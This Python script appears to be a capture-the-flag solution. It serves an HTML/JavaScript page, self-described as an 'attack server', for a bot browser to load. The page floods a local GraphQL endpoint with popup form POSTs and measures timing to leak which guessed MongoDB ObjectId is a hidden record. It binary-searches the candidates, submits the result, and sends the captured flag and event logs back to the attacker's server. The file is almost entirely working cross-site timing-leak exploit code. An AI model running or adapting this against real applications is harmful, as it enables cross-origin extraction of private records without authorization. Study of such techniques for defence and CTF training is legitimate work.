#!/usr/bin/env python3
import json
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlparse


ROOT = Path(__file__).resolve().parent
EVENTS = ROOT / "bot_events.jsonl"
PORT = 8765


PAYLOAD = r"""
<!doctype html>
<meta charset="utf-8">
<title>mango</title>
<pre id="out">starting</pre>
<script>
const TARGET = "http://127.0.0.1:3000";
const GQL = "http://127.0.0.1:3001/graphql";
const FLOOD = 8;
const out = document.getElementById("out");
let seq = 0;

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

async function log(event, data = {}) {
  const row = { seq: ++seq, event, ts: Date.now(), data };
  out.textContent += "\n" + JSON.stringify(row);
  try {
    await fetch("/log", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify(row),
      keepalive: true
    });
  } catch (e) {}
}

async function api(path, body) {
  const res = await fetch(TARGET + path, {
    method: "POST",
    credentials: "include",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(body || {})
  });
  const text = await res.text();
  let data;
  try { data = JSON.parse(text); } catch { data = { raw: text }; }
  if (!res.ok) throw new Error(path + " HTTP " + res.status + " " + text.slice(0, 200));
  return data;
}

function objectIdMinus(id, offset) {
  const prefix = id.slice(0, 18);
  const ctr = parseInt(id.slice(18), 16);
  const next = (ctr - offset) & 0xffffff;
  return prefix + next.toString(16).padStart(6, "0");
}

function makeQuery(ids) {
  return "query{" + ids.map((id, i) => `a${i}:record(id:"${id}"){hit signature}`).join(" ") + "}";
}

function launchDocumentPost(ids, tag, index) {
  const name = "w" + Math.random().toString(36).slice(2);
  const query = makeQuery(ids);
  const popup = window.open("about:blank", name, `popup,width=260,height=180,left=${20 + index * 18},top=${20 + index * 18}`);
  if (!popup) return null;
  const form = document.createElement("form");
  form.method = "POST";
  form.action = GQL;
  form.enctype = "application/x-www-form-urlencoded";
  form.target = name;
  const input = document.createElement("input");
  input.type = "hidden";
  input.name = "query";
  input.value = query;
  form.append(input);
  document.body.append(form);
  form.submit();
  form.remove();
  return popup;
}

async function gqlTiming(ids, tag, timeoutMs = 18000) {
  const handles = [];
  const started = performance.now();
  for (let i = 0; i < FLOOD; i++) {
    handles.push(launchDocumentPost(ids, tag, i));
  }
  await sleep(160);
  let reason = "fetch";
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    await fetch(GQL + "?pool=" + encodeURIComponent(tag) + "&r=" + Math.random(), {
      method: "POST",
      mode: "cors",
      cache: "no-store",
      headers: { "content-type": "text/plain" },
      body: "x",
      signal: controller.signal
    });
    clearTimeout(timer);
  } catch (e) {
    reason = "fetch-error:" + String(e && e.name ? e.name : e);
  }
  const ms = performance.now() - started;
  for (const h of handles) {
    try { if (h && !h.closed) h.close(); } catch (e) {}
  }
  return { ms, reason, count: ids.length, tag, flood: FLOOD };
}

async function timed(ids, tag) {
  const result = await gqlTiming(ids, tag);
  await log("timing", result);
  await sleep(80);
  return result.ms;
}

async function chooseHit(ids, round) {
  const fake = "000000000000000000000000";
  const miss1 = await timed([fake], `r${round}-miss1`);
  const full = await timed(ids, `r${round}-full`);
  await log("calibration", { round, miss1, full, delta: full - miss1, candidates: ids.length });

  let cur = ids.slice();
  let depth = 0;
  while (cur.length > 1) {
    const mid = Math.ceil(cur.length / 2);
    const left = cur.slice(0, mid);
    const right = cur.slice(mid);
    const l = await timed(left, `r${round}-d${depth}-L-${left.length}`);
    const r = await timed(right, `r${round}-d${depth}-R-${right.length}`);
    await log("branch", { round, depth, left: l, right: r, leftCount: left.length, rightCount: right.length });
    cur = l >= r ? left : right;
    depth += 1;
  }

  const cand = cur[0];
  const near = ids.find(x => x !== cand) || fake;
  const c1 = await timed([cand], `r${round}-confirm-cand1`);
  const n1 = await timed([near], `r${round}-confirm-near1`);
  const c2 = await timed([cand], `r${round}-confirm-cand2`);
  const n2 = await timed([near], `r${round}-confirm-near2`);
  await log("confirm", { round, cand, near, candTimes: [c1, c2], nearTimes: [n1, n2] });
  return cand;
}

async function solve() {
  await log("start", { ua: navigator.userAgent, origin: location.origin });
  const reg = await api("/api/register", { name: "whale" });
  await log("registered", reg);

  for (let round = 1; round <= 4; round++) {
    const started = await api("/api/round/start", {});
    await log("round_started", started);
    const pub = started.publicRecord.id;
    const ids = [];
    for (let off = 101; off <= 521; off++) ids.push(objectIdMinus(pub, off));
    const recordId = await chooseHit(ids, round);
    await log("candidate", { round, recordId });
    const submitted = await api("/api/round/submit", { recordId });
    await log("submitted", submitted);
    if (submitted.final) {
      await log("flag", { flag: submitted.final });
      break;
    }
  }
  await log("done");
}

solve().catch(async (e) => {
  await log("error", { message: String(e), stack: e && e.stack ? String(e.stack) : "" });
});
</script>
"""


class Handler(BaseHTTPRequestHandler):
    def _send(self, status, body, content_type="text/plain; charset=utf-8"):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(status)
        self.send_header("content-type", content_type)
        self.send_header("content-length", str(len(body)))
        self.send_header("access-control-allow-origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        parsed = urlparse(self.path)
        if parsed.path == "/":
            return self._send(200, PAYLOAD, "text/html; charset=utf-8")
        if parsed.path == "/events":
            if EVENTS.exists():
                return self._send(200, EVENTS.read_text())
            return self._send(200, "")
        return self._send(404, "not found")

    def do_POST(self):
        parsed = urlparse(self.path)
        length = int(self.headers.get("content-length", "0"))
        raw = self.rfile.read(length)
        if parsed.path == "/log":
            try:
                data = json.loads(raw.decode() or "{}")
            except Exception:
                data = {"raw": raw.decode(errors="replace")}
            data["_server_time"] = time.time()
            with EVENTS.open("a") as f:
                f.write(json.dumps(data, sort_keys=True) + "\n")
            print(json.dumps(data, sort_keys=True), flush=True)
            return self._send(204, b"")
        return self._send(404, "not found")

    def log_message(self, fmt, *args):
        return


def main():
    EVENTS.write_text("")
    server = ThreadingHTTPServer(("127.0.0.1", PORT), Handler)
    print(f"attack server http://127.0.0.1:{PORT}/", flush=True)
    server.serve_forever()


if __name__ == "__main__":
    main()
